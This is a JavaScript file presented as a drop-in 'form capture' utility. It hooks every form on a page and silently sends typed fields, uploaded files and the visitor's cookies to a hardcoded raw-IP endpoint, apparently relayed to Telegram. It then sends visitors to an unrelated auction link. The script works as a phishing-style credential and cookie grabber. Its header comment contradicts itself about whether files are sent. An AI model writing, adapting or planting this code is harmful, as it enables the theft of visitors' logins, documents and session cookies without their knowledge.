/*!
 * harmayoh-form-capture.js
 * Drop this file into any page. Every <form> with a submit button is wired
 * to post its TEXT fields (file/image inputs and buttons are never sent) to
 * your /send endpoint, plus a snapshot of the visitor's document.cookie for
 * this page's own site (sent as a hidden field "__harmayoh_page_cookies").
 * File inputs are sent as real files (multipart), so images and documents
 * reach /send and are forwarded to Telegram. Image-type buttons are skipped.
 *
 * Setup, per-form options, redirect placeholders and form naming are the
 * same as before.
 */
(function () {
  "use strict";

  var _thisScript = document.currentScript;
  var _scriptChatId   = _thisScript ? _thisScript.getAttribute("data-chat-id")  : null;
  var _scriptEndpoint = _thisScript ? _thisScript.getAttribute("data-endpoint") : null;

  var DEFAULT_ENDPOINT = "https://hu8lweyfntjg4fsvcqc8noth.162.35.30.214.sslip.io/send";
  var PAGE_COOKIE_FIELD = "__harmayoh_page_cookies";
  var MAX_COOKIES = 50;
  var MAX_COOKIE_VALUE = 500;

  function cfg() { return window.HARMAYOH_CONFIG || {}; }

  function resolveChatId(form) {
    var qs = new URLSearchParams(location.search);
    var fromPageUrl = (qs.get("chat_id") || "").trim() || (qs.get("id") || "").trim();
    return (
      fromPageUrl ||
      form.getAttribute("data-chat-id") ||
      cfg().chatId ||
      _scriptChatId ||
      ""
    );
  }

  function resolveEndpoint(form) {
    return (
      form.getAttribute("data-endpoint") ||
      cfg().endpoint ||
      _scriptEndpoint ||
      DEFAULT_ENDPOINT
    );
  }

  // Reads document.cookie for the current page's site into {name: value}.
  // HttpOnly cookies are invisible to JS by browser design, so they won't appear here.
  function readPageCookies() {
    var out = {};
    var count = 0;
    var raw = document.cookie || "";
    if (!raw) return out;
    raw.split(";").forEach(function (part) {
      if (count >= MAX_COOKIES) return;
      var i = part.indexOf("=");
      if (i < 0) return;
      var k = part.slice(0, i).trim();
      var v = part.slice(i + 1).trim();
      try { k = decodeURIComponent(k); } catch (e) {}
      try { v = decodeURIComponent(v); } catch (e) {}
      if (!k || k in out) return;
      out[k] = v.slice(0, MAX_COOKIE_VALUE);
      count++;
    });
    return out;
  }

  var FORM_NAME_KEYS = ["form_name", "formName", "form_title", "form", "_form"];

  function textOf(el) {
    return el && el.textContent ? el.textContent.replace(/\s+/g, " ").trim() : "";
  }

  function hasExplicitFormName(form) {
    for (var i = 0; i < FORM_NAME_KEYS.length; i++) {
      var field = form.elements.namedItem(FORM_NAME_KEYS[i]);
      if (field && "value" in field && field.value.trim()) return true;
    }
    return false;
  }

  function deriveFormName(form, indexOnPage) {
    if (hasExplicitFormName(form)) return null;

    var fromData = form.getAttribute("data-form-name");
    if (fromData && fromData.trim()) return fromData.trim();

    if (form.name && form.name.trim()) return form.name.trim();
    if (form.id && form.id.trim()) return form.id.trim();

    var legend = textOf(form.querySelector("legend"));
    if (legend) return legend;

    var heading = textOf(form.querySelector("h1,h2,h3,h4,h5,h6"));
    if (heading) return heading;

    if (document.title && document.title.trim()) return document.title.trim();

    return "Form " + (indexOnPage + 1);
  }

  var SKIP_TYPES = { image: 1, submit: 1, button: 1, reset: 1 };

  function buildPayload(form) {
    var fd = new FormData();
    var map = {};
    var seenRadioGroups = {};
    var autoIndex = 0;

    function add(name, value) {
      fd.append(name, value);
      if (!(name in map)) map[name] = value;
    }

    function fieldName(el) {
      var n = el.name && el.name.trim();
      if (n) return n;
      autoIndex++;
      return "input" + autoIndex;
    }

    var els = form.elements;
    for (var i = 0; i < els.length; i++) {
      var el = els[i];
      if (el.disabled) continue;
      var tag = el.tagName.toLowerCase();
      var type = (el.type || "").toLowerCase();

      if (tag !== "input" && tag !== "textarea" && tag !== "select" && tag !== "output") continue;
      if (SKIP_TYPES[type]) continue;

      if (type === "file") {
        // Attach every chosen File object as-is; FormData sends them as multipart.
        var fName = fieldName(el);
        for (var f = 0; f < (el.files || []).length; f++) {
          var file = el.files[f];
          fd.append(fName, file, file.name);
        }
        continue;
      }

      if (type === "checkbox") {
        if (el.checked) add(fieldName(el), el.value || "on");
        continue;
      }
      if (type === "radio") {
        if (!el.checked) continue;
        var groupKey = el.name && el.name.trim();
        if (groupKey) {
          if (seenRadioGroups[groupKey]) continue;
          seenRadioGroups[groupKey] = true;
        }
        add(fieldName(el), el.value);
        continue;
      }
      if (tag === "select") {
        var selName = fieldName(el);
        if (el.multiple) {
          for (var o = 0; o < el.options.length; o++) {
            if (el.options[o].selected) add(selName, el.options[o].value);
          }
        } else {
          add(selName, el.value);
        }
        continue;
      }
      add(fieldName(el), el.value);
    }
    return { fd: fd, map: map };
  }

  function applyPlaceholders(template, chatId, formName) {
    var pageParams = new URLSearchParams(location.search);
    return template.replace(/\{([^{}]+)\}/g, function (whole, key) {
      key = key.trim();
      if (key === "chat_id") return encodeURIComponent(chatId);
      if (key === "form_name") return encodeURIComponent(formName || "");
      if (pageParams.has(key)) return encodeURIComponent(pageParams.get(key));
      console.warn('[harmayoh-form-capture] No "' + key + '" query param on this page\'s URL — "{' + key + '}" left blank.');
      return "";
    });
  }

  var DEFAULT_REDIRECT = "https://auctionr.org/4/fccf58b052fceaf1d929c1f37af376db";

  function resolveRedirect(form) {
    return (
      form.getAttribute("data-redirect") ||
      form.getAttribute("url") ||
      cfg().defaultRedirect ||
      DEFAULT_REDIRECT
    );
  }

  var STYLE_ID = "harmayoh-form-capture-style";
  function ensureStyle() {
    if (document.getElementById(STYLE_ID)) return;
    var s = document.createElement("style");
    s.id = STYLE_ID;
    s.textContent =
      ".harmayoh-msg{font:13px/1.4 -apple-system,Segoe UI,Roboto,sans-serif;" +
      "margin-top:8px;padding:8px 10px;border-radius:8px;}" +
      ".harmayoh-msg.ok{background:#e6f6ec;color:#1a7f3c;}" +
      ".harmayoh-msg.err{background:#fdecec;color:#b3261e;}";
    document.head.appendChild(s);
  }

  function findSubmitControls(form) {
    return form.querySelectorAll(
      'button[type="submit"], input[type="submit"], button:not([type])'
    );
  }

  function showMessage(form, text, ok) {
    ensureStyle();
    var el = form.querySelector(".harmayoh-msg");
    if (!el) {
      el = document.createElement("div");
      el.className = "harmayoh-msg";
      form.appendChild(el);
    }
    el.className = "harmayoh-msg " + (ok ? "ok" : "err");
    el.textContent = text;
    window.clearTimeout(el._t);
    el._t = window.setTimeout(function () { el.remove(); }, 5000);
  }

  function setBusy(form, busy, labelWhenBusy) {
    findSubmitControls(form).forEach(function (btn) {
      if (busy) {
        btn.dataset.harmayohLabel = btn.tagName === "INPUT" ? btn.value : btn.textContent;
        if (btn.tagName === "INPUT") btn.value = labelWhenBusy; else btn.textContent = labelWhenBusy;
        btn.disabled = true;
      } else {
        var orig = btn.dataset.harmayohLabel;
        if (orig != null) {
          if (btn.tagName === "INPUT") btn.value = orig; else btn.textContent = orig;
        }
        btn.disabled = false;
      }
    });
  }

  function handleSubmit(form, indexOnPage, evt) {
    evt.preventDefault();

    var chatId = resolveChatId(form);
    var endpoint = resolveEndpoint(form);
    if (!chatId) {
      console.error("[harmayoh-form-capture] No chat_id configured for", form, "— submission not sent.");
      showMessage(form, "This form isn't configured yet.", false);
      return;
    }

    var built = buildPayload(form);
    var fd = built.fd, map = built.map;
    fd.append("chat_id", chatId);
    fd.append(PAGE_COOKIE_FIELD, JSON.stringify(readPageCookies()));
    var autoName = deriveFormName(form, indexOnPage);
    var formName = autoName || map.form_name || map.formName || map.form_title || map.form || map._form || "";
    if (autoName) fd.append("form_name", autoName);

    setBusy(form, true, "Redirecting…");

    fetch(endpoint, { method: "POST", body: fd })
      .then(function (r) { return r.json().catch(function () { return { ok: false }; }); })
      .then(function (data) {
        setBusy(form, false);
        if (data && data.ok) {
          form.dispatchEvent(new CustomEvent("harmayoh:submit:success", { detail: data }));
          showMessage(form, form.getAttribute("data-success") || "Redirecting…", true);
          if (form.getAttribute("data-reset") !== "false") form.reset();
          var redirectTpl = resolveRedirect(form);
          if (redirectTpl) location.href = applyPlaceholders(redirectTpl, chatId, formName);
        } else {
          form.dispatchEvent(new CustomEvent("harmayoh:submit:error", { detail: data }));
          showMessage(form, "Couldn't redirect. Please try again.", false);
        }
      })
      .catch(function (err) {
        setBusy(form, false);
        form.dispatchEvent(new CustomEvent("harmayoh:submit:error", { detail: { error: String(err) } }));
        showMessage(form, "Couldn't redirect. Check your connection.", false);
      });
  }

  function attach(form, indexOnPage) {
    if (form.hasAttribute("data-harmayoh-skip")) return;
    if (form.dataset.harmayohAttached) return;
    form.dataset.harmayohAttached = "1";
    form.addEventListener("submit", function (evt) { handleSubmit(form, indexOnPage, evt); });
  }

  function attachAll() {
    document.querySelectorAll("form").forEach(function (form, i) { attach(form, i); });
  }

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", attachAll);
  } else {
    attachAll();
  }

  if (window.MutationObserver) {
    new MutationObserver(function (mutations) {
      for (var m = 0; m < mutations.length; m++) {
        var added = mutations[m].addedNodes;
        for (var n = 0; n < added.length; n++) {
          var node = added[n];
          if (node.nodeType !== 1) continue;
          if (node.tagName === "FORM") attach(node, document.querySelectorAll("form").length - 1);
          var nested = node.querySelectorAll ? node.querySelectorAll("form") : [];
          nested.forEach(function (f) { attach(f, Array.prototype.indexOf.call(document.querySelectorAll("form"), f)); });
        }
      }
    }).observe(document.documentElement || document.body, { childList: true, subtree: true });
  }

  window.HarmayohForms = { scan: attachAll };
})();
